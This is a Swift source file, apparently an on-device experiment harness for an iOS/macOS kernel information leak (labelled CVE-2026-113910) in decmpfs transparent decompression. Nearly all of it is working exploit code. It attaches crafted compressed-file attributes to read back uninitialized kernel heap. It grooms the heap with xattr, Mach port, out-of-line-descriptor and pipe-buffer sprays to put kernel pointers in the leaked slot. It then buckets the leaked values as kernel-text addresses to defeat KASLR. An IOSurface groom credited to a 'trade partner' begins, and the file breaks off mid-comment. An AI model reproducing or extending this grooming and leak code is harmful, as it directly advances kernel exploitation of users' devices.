import Foundation
import Darwin
import IOSurface

// MARK: - DecmpfsSweep — CVE-2026-113910 on-device experiment (read-only)
//
// Replicates the Cinder27 8-configuration chunk sweep against a compressed
// file in OUR container (lab/decmpfs_sweep.py generates the vectors host-side;
// this module attaches them and measures what the kernel does).
//
// Hypothesis: a chunked-zlib stream with `produce=0` (valid zlib that inflates
// to zero bytes) makes the kernel promise 64 KiB/chunk while writing nothing —
// the read-back would then return UNINITIALIZED kernel heap = a KASLR step.
//
// Lab rules honoured:
// - Step-0 gate FIRST: can this process setxattr com.apple.decmpfs at all?
//   If the gate fails (EPERM), the hostile configs are never attached.
// - Every stage journaled BEFORE firing, to Documents/decmpfs_results.log.
// - Read-only: no pointer dereference. 8-byte aligned values are CLASSIFIED
//   (coarse buckets), never followed.
// - All results labeled [O]/[I]/[D].

enum DecmpfsSweep {

    static let xattrName = "com.apple.decmpfs"
    static let rfName = "com.apple.ResourceFork"

    // MARK: journal (same discipline as VTLadder's RunLog)

    final class Log {
        var lines: [String] = []
        let fileURL: URL
        init() {
            fileURL = FileManager.default
                .urls(for: .documentDirectory, in: .userDomainMask)[0]
                .appendingPathComponent("decmpfs_results.log")
        }
        func append(_ s: String) {
            lines.append(s)
            NSLog("[DECMPSWEEP] %@", s)
            let stamped = String(format: "%.3f %@\n", Date().timeIntervalSince1970, s)
            if let fh = FileHandle(forWritingAtPath: fileURL.path) {
                defer { try? fh.close() }
                fh.seekToEndOfFile()
                fh.write(stamped.data(using: .utf8)!)
                fh.synchronizeFile()
            } else {
                try? stamped.write(toFile: fileURL.path, atomically: true, encoding: .utf8)
            }
        }
    }

    // MARK: vector loading (blobs generated host-side by lab/decmpfs_sweep.py)

    struct Vector {
        let name: String
        let note: String
        let baselineValid: Bool
        let decmpfs: Data          // xattr blob
        let rfork: Data            // resource fork blob (may be empty)
        let original: Data         // what a healthy read-back must return
    }

    static func loadVectors() -> [Vector] {
        let docs = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
        let root = docs.appendingPathComponent("decmpfs_vectors")
        guard let manifestData = try? Data(contentsOf: root.appendingPathComponent("manifest.json")),
              let manifest = try? JSONSerialization.jsonObject(with: manifestData) as? [String: Any],
              let configs = manifest["configs"] as? [[String: Any]] else {
            return []
        }
        var out: [Vector] = []
        for c in configs {
            guard let name = c["name"] as? String else { continue }
            let note = (c["note"] as? String) ?? ""
            let baselineValid = (c["baseline_valid"] as? Bool) ?? false
            let dir = root.appendingPathComponent(name)
            guard let hex = try? String(contentsOf: dir.appendingPathComponent("decmpfs.hex"), encoding: .utf8),
                  let decmpfs = Data(hexString: hex.trimmingCharacters(in: .whitespacesAndNewlines)),
                  let original = try? Data(contentsOf: dir.appendingPathComponent("original.bin")) else {
                continue
            }
            // rfork.bin may legitimately be ABSENT for inline (non-chunked)
            // configs; the bridge cannot push a zero-byte file (its tokenizer
            // drops empty args, so writefile/appendfile with "" never lands).
            // Absent == empty for our purposes: inline configs set no rfork.
            let rfork = (try? Data(contentsOf: dir.appendingPathComponent("rfork.bin"))) ?? Data()
            out.append(Vector(name: name, note: note, baselineValid: baselineValid,
                              decmpfs: decmpfs, rfork: rfork, original: original))
        }
        return out
    }


    // MARK: repeat runs — raw read-back capture for leak analysis

    /// Runs the given configs (default: all hostile ones) `times` times,
    /// saving each raw read-back to Documents/decmpfs_reads/<cfg>_r<k>.bin
    /// and logging per-run classification + kernel-range values so the host
    /// can test stability across runs.
    static func repeatSweep(times: Int, only: [String]?) -> [String] {
        let log = Log()
        let n = min(max(times, 1), 50)
        log.append("=== decmpfs repeat start (x\(n)) ===")
        let vectors = loadVectors().filter { v in
            guard let only = only, !only.isEmpty else { return !v.baselineValid }
            return only.contains(v.name)
        }
        guard !vectors.isEmpty else {
            log.append("repeat: no matching vectors [O]")
            return log.lines
        }
        let readsDir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("decmpfs_reads")
        try? FileManager.default.createDirectory(at: readsDir,
                                                 withIntermediateDirectories: true)
        let tmp = FileManager.default.temporaryDirectory
        for run in 1...n {
            for v in vectors {
                let p = tmp.appendingPathComponent("decmp_rep_\(v.name)").path
                try? FileManager.default.removeItem(atPath: p)
                guard FileManager.default.createFile(atPath: p, contents: v.original) else {
                    log.append("r\(run) \(v.name): create failed [O]")
                    continue
                }
                if !v.rfork.isEmpty {
                    let r = setXattr(p, name: rfName, value: v.rfork)
                    if r != 0 {
                        log.append("r\(run) \(v.name): rfork setxattr errno \(r) [O]")
                        try? FileManager.default.removeItem(atPath: p)
                        continue
                    }
                }
                let r2 = setXattr(p, name: xattrName, value: v.decmpfs)
                if r2 != 0 {
                    log.append("r\(run) \(v.name): decmpfs setxattr errno \(r2) [O]")
                    try? FileManager.default.removeItem(atPath: p)
                    continue
                }
                let fh = FileHandle(forWritingAtPath: p)
                try? fh?.truncate(atOffset: 0)
                try? fh?.close()
                let cf = chflags(p, UInt32(UF_COMPRESSED))
                if cf != 0 {
                    log.append("r\(run) \(v.name): chflags errno \(errno) [O]")
                    try? FileManager.default.removeItem(atPath: p)
                    continue
                }
                let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
                let st = (try? FileManager.default.attributesOfItem(atPath: p))?[FileAttributeKey.size] as? Int ?? -1
                try? got.write(to: readsDir.appendingPathComponent("\(v.name)_r\(run).bin"))
                var buckets: [String: Int] = [:]
                var kr: [String] = []
                if got.count >= 8 {
                    for off in stride(from: 0, to: got.count - 7, by: 8) {
                        let val = got.withUnsafeBytes {
                            $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                        }
                        let b = classify(val)
                        buckets[b, default: 0] += 1
                        if b.hasPrefix("kernel"), kr.count < 12 {
                            kr.append(String(format: "+0x%04x=0x%016llx", off, val))
                        }
                    }
                }
                let desc = buckets.sorted { $0.key < $1.key }
                    .map { "\($0.key)=\($0.value)" }.joined(separator: " ")
                let krs = kr.isEmpty ? "" : "  KR: " + kr.joined(separator: " ")
                log.append("r\(run) \(v.name): stat=\(st) read=\(got.count)B \(desc)\(krs)")
                try? FileManager.default.removeItem(atPath: p)
            }
        }
        log.append("=== decmpfs repeat end ===")
        return log.lines
    }

    // MARK: groom — spray kernel heap with known-fill buffers, free, then
    // trigger the produce=0 read. Tests whether the hole content becomes
    // attacker-influenced (fill-pattern hits) and whether pointer-form
    // values (0xfffffff0xxxxxxxx) surface — the KASLR step.

    static func groomSweep(times: Int) -> [String] {
        let log = Log()
        let n = min(max(times, 1), 20)
        log.append("=== decmpfs groom start (x\(n)) ===")
        guard let v = loadVectors().first(where: { $0.name == "chunked-produce0-one" }) else {
            log.append("groom: chunked-produce0-one vector missing — push vectors first [O]")
            return log.lines
        }
        let readsDir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("decmpfs_reads")
        try? FileManager.default.createDirectory(at: readsDir, withIntermediateDirectories: true)
        let tmp = FileManager.default.temporaryDirectory
        let sizes = [4096, 8192, 16384, 32768, 65536]

        for run in 1...n {
            let fill = UInt8(0x40 + (run % 15)) // 0x41, 0x42, … unique per run
            let payload = Data(repeating: fill, count: sizes[run % sizes.count])

            // spray: kernel allocates a buffer per xattr value; removing the
            // xattr frees it, leaving known-fill holes in kalloc zones
            var sprayed = 0
            for i in 0..<12 {
                let sp = tmp.appendingPathComponent("groom_\(i)").path
                try? FileManager.default.removeItem(atPath: sp)
                guard FileManager.default.createFile(atPath: sp, contents: Data([fill])) else { continue }
                let nm = "com.apple.groom.\(i)"
                if setXattr(sp, name: nm, value: payload) == 0 { sprayed += 1 }
                if i % 2 == 0 { _ = removeXattr(sp, name: nm) } // free half of them
                try? FileManager.default.removeItem(atPath: sp)
            }

            // mach port spray: shifts kernel ipc heap state
            var ports: [mach_port_t] = []
            for _ in 0..<64 {
                var port: mach_port_t = 0
                if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &port) == KERN_SUCCESS {
                    ports.append(port)
                }
            }

            // trigger: produce=0 read-back through transparent decompression
            let p = tmp.appendingPathComponent("groom_trigger").path
            try? FileManager.default.removeItem(atPath: p)
            _ = FileManager.default.createFile(atPath: p, contents: v.original)
            var attachOk = true
            if !v.rfork.isEmpty, setXattr(p, name: rfName, value: v.rfork) != 0 { attachOk = false }
            if attachOk, setXattr(p, name: xattrName, value: v.decmpfs) != 0 { attachOk = false }
            if attachOk {
                let fh = FileHandle(forWritingAtPath: p)
                try? fh?.truncate(atOffset: 0)
                try? fh?.close()
                attachOk = chflags(p, UInt32(UF_COMPRESSED)) == 0
            }
            guard attachOk else {
                log.append("g r\(run): trigger attach failed [O]")
                try? FileManager.default.removeItem(atPath: p)
                for port in ports { mach_port_destroy(mach_task_self_, port) }
                continue
            }

            let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
            try? got.write(to: readsDir.appendingPathComponent("groom_r\(run).bin"))

            // classify: buckets + pointer-form values + fill-pattern hits in the 64 KiB hole
            var buckets: [String: Int] = [:]
            var ptrs: [String] = []
            var patternHits = 0
            if got.count >= 8 {
                for off in stride(from: 0, to: got.count - 7, by: 8) {
                    let val = got.withUnsafeBytes {
                        $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                    }
                    let b = classify(val)
                    buckets[b, default: 0] += 1
                    if b == "kernel-text?", ptrs.count < 12 {
                        ptrs.append(String(format: "+0x%04x=0x%016llx", off, val))
                    }
                }
                for off in stride(from: 0, to: min(got.count - 7, 65536), by: 8) {
                    if got[off..<off+8].allSatisfy({ $0 == fill }) { patternHits += 1 }
                }
            }
            let desc = buckets.sorted { $0.key < $1.key }
                .map { "\($0.key)=\($0.value)" }.joined(separator: " ")
            let ps = ptrs.isEmpty ? "" : "  PTR: " + ptrs.joined(separator: " ")
            log.append("g r\(run): sprayed=\(sprayed) ports=\(ports.count) fill=0x\(String(fill, radix: 16)) pattern_hits=\(patternHits) read=\(got.count)B \(desc)\(ps)")

            try? FileManager.default.removeItem(atPath: p)
            for port in ports { mach_port_destroy(mach_task_self_, port) }
        }
        log.append("=== decmpfs groom end ===")
        return log.lines
    }

// MARK: groom-ports - allocate -> free pointer-rich kernel structures
    // (large complex Mach messages whose queued ipc_kmsg buffers are packed
    // with ipc_port kernel pointers) immediately before the produce=0 trigger.

    static func groomPortsSweep(times: Int) -> [String] {
        let log = Log()
        let n = min(max(times, 1), 20)
        log.append("=== decmpfs groom-ports start (x\(n)) ===")
        guard let v = loadVectors().first(where: { $0.name == "chunked-produce0-one" }) else {
            log.append("groom-ports: chunked-produce0-one vector missing - push vectors first [O]")
            return log.lines
        }
        let readsDir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("decmpfs_reads")
        try? FileManager.default.createDirectory(at: readsDir, withIntermediateDirectories: true)
        let tmp = FileManager.default.temporaryDirectory

        for run in 1...n {
            let fill = UInt8(0x40 + (run % 15)) // 0x41, 0x42, ... unique per run

            // (a) xattr fill spray - same attribution as groomSweep
            var sprayed = 0
            for i in 0..<12 {
                let sp = tmp.appendingPathComponent("gp_\(i)").path
                try? FileManager.default.removeItem(atPath: sp)
                guard FileManager.default.createFile(atPath: sp, contents: Data([fill])) else { continue }
                let nm = "com.apple.groom.\(i)"
                if setXattr(sp, name: nm, value: Data(repeating: fill, count: 65536)) == 0 { sprayed += 1 }
                if i % 2 == 0 { _ = removeXattr(sp, name: nm) }
                try? FileManager.default.removeItem(atPath: sp)
            }

            // (b) pointer-rich spray LAST (closest to the trigger): large
            // complex Mach messages queue as ipc_kmsg buffers packed with
            // ipc_port kernel pointers; destroying each holder frees one
            // kmsg immediately before the hole is allocated.
            var srcPorts: [mach_port_t] = []
            for _ in 0..<48 {
                var p: mach_port_t = 0
                if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS {
                    srcPorts.append(p)
                }
            }
            var sendRights = 0
            for p in srcPorts {
                if mach_port_insert_right(mach_task_self_, p, p,
                                          mach_port_t(MACH_MSG_TYPE_MAKE_SEND)) == KERN_SUCCESS {
                    sendRights += 1
                }
            }
            var holders: [mach_port_t] = []
            for _ in 0..<16 {
                var h: mach_port_t = 0
                if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &h) == KERN_SUCCESS {
                    // name must hold a send right to be a valid mach_msg destination
                    if mach_port_insert_right(mach_task_self_, h, h,
                                              mach_port_t(MACH_MSG_TYPE_MAKE_SEND)) == KERN_SUCCESS {
                        holders.append(h)
                    } else {
                        mach_port_destroy(mach_task_self_, h)
                    }
                }
            }
            var sentOK = 0
            var sendKRs: [String] = []
            if !holders.isEmpty, sendRights > 0 {
                for h in holders {
                    if let msg = buildPortMsg(senders: srcPorts, descCount: 5440) {
                        let kr = sendPortMsg(msg, remote: h)
                        if kr == KERN_SUCCESS { sentOK += 1 }
                        else { sendKRs.append(String(format: "0x%x", kr)) }
                    }
                }
            }
            for h in holders { mach_port_destroy(mach_task_self_, h) }
            for p in srcPorts { mach_port_destroy(mach_task_self_, p) }

            // (c) trigger: produce=0 read-back through transparent decompression
            let p = tmp.appendingPathComponent("groom_ports_trigger").path
            try? FileManager.default.removeItem(atPath: p)
            _ = FileManager.default.createFile(atPath: p, contents: v.original)
            var attachOk = true
            if !v.rfork.isEmpty, setXattr(p, name: rfName, value: v.rfork) != 0 { attachOk = false }
            if attachOk, setXattr(p, name: xattrName, value: v.decmpfs) != 0 { attachOk = false }
            if attachOk {
                let fh = FileHandle(forWritingAtPath: p)
                try? fh?.truncate(atOffset: 0)
                try? fh?.close()
                attachOk = chflags(p, UInt32(UF_COMPRESSED)) == 0
            }
            guard attachOk else {
                log.append("gp r\(run): trigger attach failed [O]")
                try? FileManager.default.removeItem(atPath: p)
                continue
            }

            let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
            try? got.write(to: readsDir.appendingPathComponent("groom_ports_r\(run).bin"))

            // classify: buckets + pointer-form values + fill hits in the 64 KiB hole
            var buckets: [String: Int] = [:]
            var ptrs: [String] = []
            var patternHits = 0
            if got.count >= 8 {
                for off in stride(from: 0, to: got.count - 7, by: 8) {
                    let val = got.withUnsafeBytes {
                        $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                    }
                    let b = classify(val)
                    buckets[b, default: 0] += 1
                    if b.hasPrefix("kernel"), ptrs.count < 12 {
                        ptrs.append(String(format: "+0x%04x=0x%016llx(%@)", off, val, b))
                    }
                }
                for off in stride(from: 0, to: min(got.count - 7, 65536), by: 8) {
                    if got[off..<off+8].allSatisfy({ $0 == fill }) { patternHits += 1 }
                }
            }
            let desc = buckets.sorted { $0.key < $1.key }
                .map { "\($0.key)=\($0.value)" }.joined(separator: " ")
            let ps = ptrs.isEmpty ? "" : "  PTR: " + ptrs.joined(separator: " ")
            log.append("gp r\(run): sprayed=\(sprayed) kmsgs=\(sentOK)/\(holders.count)\(sendKRs.isEmpty ? "" : " kr=" + sendKRs.joined(separator: ",")) fill=0x\(String(fill, radix: 16)) pattern_hits=\(patternHits) read=\(got.count)B \(desc)\(ps)")

            try? FileManager.default.removeItem(atPath: p)
        }
        log.append("=== decmpfs groom-ports end ===")
        return log.lines
    }

    /// Complex Mach message: header + body + `descCount` port descriptors,
    /// each holding a send right. While queued, the kernel ipc_kmsg buffer
    /// packs the corresponding ipc_port kernel pointers - pointer-rich heap.
    static func buildPortMsg(senders: [mach_port_t], descCount: Int) -> Data? {
        guard descCount > 0, !senders.isEmpty else { return nil }
        let hdrSize = 24   // mach_msg_header_t (arm64)
        let descSize = 12  // mach_msg_port_descriptor_t (arm64)
        let msgSize = hdrSize + 4 + descCount * descSize
        var buf = Data(count: msgSize)
        buf.withUnsafeMutableBytes { raw in
            let u = raw.bindMemory(to: UInt32.self)
            u[0] = 19 | 0x8000_0000          // msgh_bits: COPY_SEND | COMPLEX
            u[1] = UInt32(msgSize)           // msgh_size
            u[6] = UInt32(descCount)         // body: descriptor count
            for i in 0..<descCount {
                let base = 7 + i * 3         // 3 u32 = 12-byte descriptor
                u[base]     = UInt32(senders[i % senders.count])
                u[base + 1] = 0
                u[base + 2] = 19 << 16       // bits16-23=disposition(MACH_MSG_TYPE_COPY_SEND), bits24-31=type(PORT_DESCRIPTOR=0)
            }
        }
        return buf
    }

    /// Sends the pre-built complex message to `remote`. Destroying `remote`
    /// while the message is queued frees the ipc_kmsg buffer. Returns the raw
    /// mach_msg kern_return_t for diagnostics.
    static func sendPortMsg(_ msg: Data, remote: mach_port_t) -> kern_return_t {
        var m = msg
        return m.withUnsafeMutableBytes {
            (raw: UnsafeMutableRawBufferPointer) -> kern_return_t in
            let h = raw.bindMemory(to: mach_msg_header_t.self)
            h[0].msgh_remote_port = remote
            return mach_msg(h.baseAddress, MACH_SEND_MSG, h[0].msgh_size, 0,
                            mach_port_name_t(MACH_PORT_NULL),
                            MACH_MSG_TIMEOUT_NONE, mach_port_name_t(MACH_PORT_NULL))
        }
    }

    // MARK: xattr plumbing

    static func setXattr(_ path: String, name: String, value: Data) -> Int32 {
        return value.withUnsafeBytes { raw -> Int32 in
            guard let base = raw.baseAddress else { return -1 }
            return setxattr(path, name, base, value.count, 0, XATTR_NOFOLLOW)
        }
    }

    static func removeXattr(_ path: String, name: String) -> Int32 {
        return removexattr(path, name, XATTR_NOFOLLOW)
    }

    static func getXattr(_ path: String, name: String) -> Data? {
        let size = getxattr(path, name, nil, 0, 0, XATTR_NOFOLLOW)
        guard size > 0 else { return nil }
        var buf = Data(count: size)
        let r = buf.withUnsafeMutableBytes { raw -> Int in
            getxattr(path, name, raw.baseAddress, size, 0, XATTR_NOFOLLOW)
        }
        return r > 0 ? buf : nil
    }

    // MARK: 8-byte aligned classification [I — coarse buckets, never dereferenced]

    static func classify(_ v: UInt64) -> String {
        if v == 0 { return "zero" }
        if v < 0x1_0000 { return "small-int" }
        if v >= 0x1_0000_0000 && v < 0x8_0000_0000 { return "user-range" }
        if v >= 0xffff_fff0_0000_0000 {
            // kernelcache text is observed at 0xfffffff007004000 [O]; coarse split
            if v < 0xffff_fff0_4000_0000 { return "kernel-text?" }
            return "kernel-data/other?"
        }
        return "other"
    }

    static func classifyReadback(_ data: Data, log: Log) {
        guard data.count >= 8 else { return }
        var buckets: [String: Int] = [:]
        var interesting: [String] = []
        for off in stride(from: 0, to: data.count - 7, by: 8) {
            let v = data.withUnsafeBytes { raw -> UInt64 in
                raw.loadUnaligned(fromByteOffset: off, as: UInt64.self)
            }
            let bucket = classify(v)
            buckets[bucket, default: 0] += 1
            if bucket.hasPrefix("kernel") && interesting.count < 8 {
                interesting.append(String(format: "+0x%04x 0x%016llx (%@)", off, v, bucket))
            }
        }
        log.append("  classification: " + buckets.sorted { $0.key < $1.key }
            .map { "\($0.key)=\($0.value)" }.joined(separator: " "))
        for line in interesting { log.append("    " + line) }
    }

    // MARK: Step-0 gate — is setxattr reachable from this process at all?

    static func stepZeroGate(_ log: Log) -> Bool {
        log.append("=== STEP-0 GATE ===")
        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("decmp_gate_\(Int(Date().timeIntervalSince1970))")
        guard FileManager.default.createFile(atPath: tmp.path, contents: Data([0x41])) else {
            log.append("gate: cannot create temp file [O]")
            return false
        }
        defer { try? FileManager.default.removeItem(at: tmp) }

        let probe = Data([0x66, 0x70, 0x6D, 0x63]) + Data(repeating: 0, count: 12) // LE magic
        let r = setXattr(tmp.path, name: xattrName, value: probe)
        if r != 0 {
            log.append("gate: setxattr(com.apple.decmpfs) errno=\(r) (\(String(cString: strerror(r)))) [O]")
            log.append("gate: FAILED — xattr path not reachable from this uid/sandbox; sweep refused")
            return false
        }
        let back = getXattr(tmp.path, name: xattrName)
        log.append("gate: setxattr ok, getxattr round-trip \(back != nil ? "ok" : "FAILED") [O]")
        log.append("gate: PASSED — proceeding to sweep [O]")
        return true
    }

    // MARK: groom-ool - dense kernel-pointer groom via OOL descriptors
    //
    // One complex Mach message carrying `descCount` OOL descriptors of a small
    // buffer. While the message is in flight, the kernel rewrites every OOL
    // descriptor's address field to the KERNEL VA of its own copied data, so
    // the ipc_kmsg buffer is a descriptor array dense with kernel pointers at
    // a 16-byte stride. descCount*16 bytes is kept above the 32 KiB kalloc
    // zone ceiling so the kmsg lands in the large (page-backed) allocator,
    // the same class the 128 KiB decmpfs read buffer draws from. Destroying
    // the holders frees every kmsg and copy immediately before the produce=0
    // read-back, maximising the chance the recycled descriptor pages land in
    // the disclosure slot. No xattr spray: this arm isolates the pointer-page
    // variable that groom-ports mixes with fill pages.

    static func groomOolSweep(times: Int) -> [String] {
        let log = Log()
        let n = min(max(times, 1), 20)
        log.append("=== decmpfs groom-ool start (x\(n)) ===")
        guard let v = loadVectors().first(where: { $0.name == "chunked-produce0-one" }) else {
            log.append("groom-ool: chunked-produce0-one vector missing - push vectors first [O]")
            return log.lines
        }
        let readsDir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("decmpfs_reads")
        try? FileManager.default.createDirectory(at: readsDir, withIntermediateDirectories: true)
        let tmp = FileManager.default.temporaryDirectory
        let descCount = 2600       // body = 2600*16 = 41.6 KB -> kmsg is KMA-large
        let oolSize = 256          // physical-copy OOL payload per descriptor

        for run in 1...n {
            let fill = UInt8(0x50 + (run % 12)) // unique fill per run (0x51, 0x52, ...)
            var oolBuf = Data(repeating: fill, count: oolSize)

            var holders: [mach_port_t] = []
            for _ in 0..<24 {
                var h: mach_port_t = 0
                if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &h) == KERN_SUCCESS,
                   mach_port_insert_right(mach_task_self_, h, h,
                                          mach_port_t(MACH_MSG_TYPE_MAKE_SEND)) == KERN_SUCCESS {
                    holders.append(h)
                } else if h != MACH_PORT_NULL {
                    mach_port_destroy(mach_task_self_, h)
                }
            }
            var sentOK = 0
            var sendKRs: [String] = []
            if !holders.isEmpty, let msg = buildOolMsg(buffer: &oolBuf, descCount: descCount) {
                for h in holders {
                    let kr = sendPortMsg(msg, remote: h)
                    if kr == KERN_SUCCESS { sentOK += 1 }
                    else { sendKRs.append(String(format: "0x%x", kr)) }
                }
            }
            // free every kmsg + OOL copy at once, immediately before the read
            for h in holders { mach_port_destroy(mach_task_self_, h) }

            // trigger: produce=0 read-back through transparent decompression
            let p = tmp.appendingPathComponent("groom_ool_trigger").path
            try? FileManager.default.removeItem(atPath: p)
            _ = FileManager.default.createFile(atPath: p, contents: v.original)
            var attachOk = true
            if !v.rfork.isEmpty, setXattr(p, name: rfName, value: v.rfork) != 0 { attachOk = false }
            if attachOk, setXattr(p, name: xattrName, value: v.decmpfs) != 0 { attachOk = false }
            if attachOk {
                let fh = FileHandle(forWritingAtPath: p)
                try? fh?.truncate(atOffset: 0)
                try? fh?.close()
                attachOk = chflags(p, UInt32(UF_COMPRESSED)) == 0
            }
            guard attachOk else {
                log.append("gool r\(run): trigger attach failed [O]")
                try? FileManager.default.removeItem(atPath: p)
                continue
            }
            let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
            try? got.write(to: readsDir.appendingPathComponent("groom_ool_r\(run).bin"))

            var buckets: [String: Int] = [:]
            var ptrs: [String] = []
            var patternHits = 0
            if got.count >= 8 {
                for off in stride(from: 0, to: got.count - 7, by: 8) {
                    let val = got.withUnsafeBytes {
                        $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                    }
                    let b = classify(val)
                    buckets[b, default: 0] += 1
                    if b.hasPrefix("kernel"), ptrs.count < 12 {
                        ptrs.append(String(format: "+0x%04x=0x%016llx(%@)", off, val, b))
                    }
                }
                for off in stride(from: 0, to: min(got.count - 7, 65536), by: 8) {
                    if got[off..<off+8].allSatisfy({ $0 == fill }) { patternHits += 1 }
                }
            }
            let desc = buckets.sorted { $0.key < $1.key }
                .map { "\($0.key)=\($0.value)" }.joined(separator: " ")
            let ps = ptrs.isEmpty ? "" : "  PTR: " + ptrs.joined(separator: " ")
            log.append("gool r\(run): kmsgs=\(sentOK)/\(holders.count)\(sendKRs.isEmpty ? "" : " kr=" + sendKRs.joined(separator: ",")) fill=0x\(String(fill, radix: 16)) pattern_hits=\(patternHits) read=\(got.count)B \(desc)\(ps)")

            try? FileManager.default.removeItem(atPath: p)
        }
        log.append("=== decmpfs groom-ool end ===")
        return log.lines
    }

    /// Complex Mach message: header + body + `descCount` OOL descriptors, all
    /// pointing at `buffer` with MACH_MSG_PHYSICAL_COPY. The 64-bit OOL
    /// descriptor is 16 bytes: address(8) + size(4) + flags(4) with the
    /// descriptor type in bits 24-31 and the copy type in bits 16-23.
    static func buildOolMsg(buffer: inout Data, descCount: Int) -> Data? {
        guard descCount > 0 else { return nil }
        let hdrSize = 24   // mach_msg_header_t (arm64)
        let descSize = 16  // mach_msg_ool_descriptor_t (64-bit ABI)
        let msgSize = hdrSize + 4 + descCount * descSize
        var buf = Data(count: msgSize)
        let ok = buffer.withUnsafeMutableBytes { braw -> Bool in
            guard let baddr = braw.baseAddress else { return false }
            buf.withUnsafeMutableBytes { raw in
                let u = raw.bindMemory(to: UInt32.self)
                u[0] = 19 | 0x8000_0000          // msgh_bits: COPY_SEND | COMPLEX
                u[1] = UInt32(msgSize)           // msgh_size
                u[6] = UInt32(descCount)         // body: descriptor count
                let addr = UInt64(UInt(bitPattern: baddr))
                for i in 0..<descCount {
                    let base = 7 + i * 4         // 4 u32 = 16-byte descriptor
                    u[base]     = UInt32(truncatingIfNeeded: addr)
                    u[base + 1] = UInt32(truncatingIfNeeded: addr >> 32)
                    u[base + 2] = 1 << 24        // flags: deallocate=0, copy=0(physical),
                                                 //        pad=0, type=OOL(1)<<24
                    u[base + 3] = UInt32(256)     // oolSize from the other scope
                    // every descriptor points at the same user buffer; the kernel
                    // makes its own copy per descriptor and rewrites address in
                    // the in-flight kmsg with that copy's kernel VA
                }
            }
            return true
        }
        return ok ? buf : nil
    }

    // MARK: groom-pipe - kernel pipe-buffer volume groom
    //
    // Open K pipes, write a unique-fill pattern into each (allocating the
    // kernel pipe buffer on first write), then close both ends so every
    // buffer is freed immediately before the produce=0 read-back. This arm
    // measures whether pure fill-page volume from the pipe allocator reaches
    // the disclosure slot without any xattr churn.

    static func groomPipeSweep(times: Int) -> [String] {
        let log = Log()
        let n = min(max(times, 1), 20)
        log.append("=== decmpfs groom-pipe start (x\(n)) ===")
        guard let v = loadVectors().first(where: { $0.name == "chunked-produce0-one" }) else {
            log.append("groom-pipe: chunked-produce0-one vector missing - push vectors first [O]")
            return log.lines
        }
        let readsDir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("decmpfs_reads")
        try? FileManager.default.createDirectory(at: readsDir, withIntermediateDirectories: true)
        let tmp = FileManager.default.temporaryDirectory

        for run in 1...n {
            let fill = UInt8(0x60 + (run % 12)) // unique fill per run (0x61, 0x62, ...)
            let pattern = Data(repeating: fill, count: 16384)
            var opened = 0
            for _ in 0..<48 {
                var fds: [Int32] = [0, 0]
                if pipe(&fds) == 0 {
                    let w = write(fds[1], (pattern as NSData).bytes, pattern.count)
                    if w == pattern.count {
                        opened += 1
                        close(fds[0])
                        close(fds[1])   // both ends -> kernel buffer freed now
                    } else {
                        close(fds[0]); close(fds[1])
                    }
                }
            }

            // trigger: produce=0 read-back through transparent decompression
            let p = tmp.appendingPathComponent("groom_pipe_trigger").path
            try? FileManager.default.removeItem(atPath: p)
            _ = FileManager.default.createFile(atPath: p, contents: v.original)
            var attachOk = true
            if !v.rfork.isEmpty, setXattr(p, name: rfName, value: v.rfork) != 0 { attachOk = false }
            if attachOk, setXattr(p, name: xattrName, value: v.decmpfs) != 0 { attachOk = false }
            if attachOk {
                let fh = FileHandle(forWritingAtPath: p)
                try? fh?.truncate(atOffset: 0)
                try? fh?.close()
                attachOk = chflags(p, UInt32(UF_COMPRESSED)) == 0
            }
            guard attachOk else {
                log.append("gp r\(run): trigger attach failed [O]")
                try? FileManager.default.removeItem(atPath: p)
                continue
            }
            let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
            try? got.write(to: readsDir.appendingPathComponent("groom_pipe_r\(run).bin"))

            var buckets: [String: Int] = [:]
            var ptrs: [String] = []
            var patternHits = 0
            if got.count >= 8 {
                for off in stride(from: 0, to: got.count - 7, by: 8) {
                    let val = got.withUnsafeBytes {
                        $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                    }
                    let b = classify(val)
                    buckets[b, default: 0] += 1
                    if b.hasPrefix("kernel"), ptrs.count < 12 {
                        ptrs.append(String(format: "+0x%04x=0x%016llx(%@)", off, val, b))
                    }
                }
                for off in stride(from: 0, to: min(got.count - 7, 65536), by: 8) {
                    if got[off..<off+8].allSatisfy({ $0 == fill }) { patternHits += 1 }
                }
            }
            let desc = buckets.sorted { $0.key < $1.key }
                .map { "\($0.key)=\($0.value)" }.joined(separator: " ")
            let ps = ptrs.isEmpty ? "" : "  PTR: " + ptrs.joined(separator: " ")
            log.append("gpipe r\(run): pipes=\(opened)/48 fill=0x\(String(fill, radix: 16)) pattern_hits=\(patternHits) read=\(got.count)B \(desc)\(ps)")

            try? FileManager.default.removeItem(atPath: p)
        }
        log.append("=== decmpfs groom-pipe end ===")
        return log.lines
    }

    // MARK: groom-isurf — IOSurface pointer-spray composition (trade-partner v82)
    //
    // Composition proposed by the trade partner: free IOSurface kernel objects /
    // backing stores before each produce=0 read; if the 64 KiB slot recycles a
    // freed surface page, the residue upgrades from mask junk to pointer shape.
    // Two modes disambiguate the mechanism:
    //   fill   — backing stores written with a unique marker before free. Marker
    //            hits in slot 0 [0,0x10000) PROVE the slot reused surface pages.
